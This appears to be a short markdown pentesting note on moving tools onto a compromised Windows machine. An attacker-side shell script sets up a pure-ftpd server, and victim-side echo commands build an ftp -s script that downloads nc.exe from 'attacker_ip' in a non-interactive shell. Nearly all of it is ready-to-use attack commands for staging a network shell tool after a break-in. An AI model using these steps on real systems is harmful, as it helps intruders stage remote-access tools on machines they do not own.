## Goals
* Default in most of Windows. But in interactive mode!
* Must use ftp -s:file_containing_ftp_commands
![image](https://user-images.githubusercontent.com/55306768/70625505-19456e80-1c55-11ea-9d72-06a90be7c29e.png)

In Attacker PC, to install ftp server
* apt-get update && apt-get install pure-ftpd

In Attacker PC, create setupftp.sh in [link](https://raw.githubusercontent.com/lethanhtung01011980/Notes/master/setupftp.sh)
* #!/bin/bash
* groupadd ftpgroup
* useradd -g ftpgroup -d /dev/null -s /etc ftpuser
* pure-pw useradd ftpuser -u ftpuser -d /ftphome
* pure-pw mkdb
* cd /etc/pure-ftpd/auth/
* ln -s ../conf/PureDB 60pdb
* **mkdir -p /ftphome**
* chown -R ftpuser:ftpgroup /ftphome/
* /etc/init.d/pure-ftpd restart

In attacker PC, run setupftp.sh
* chmod 755 setupftp.sh
* /setupftp.sh

In victim PC, use "echo" to create a file with FTP commands. Replace ftpuser/ftppassword. "bin" is binary mode.
* **SHOULD not have spaces before >>**
* echo open attacker_ip 21> ftp.txt
* echo USER ftpuser>> ftp.txt
* echo ftppassword>> ftp.txt
* echo bin>> ftp.txt
* echo GET nc.exe>> ftp.txt
* echo bye>> ftp.txt
* ftp -v -n -s:ftp.txt

## Copy and paste to non-interactive remote shell
* To copy content of the above file in a non-interactive remote shell 
* To execute and download a file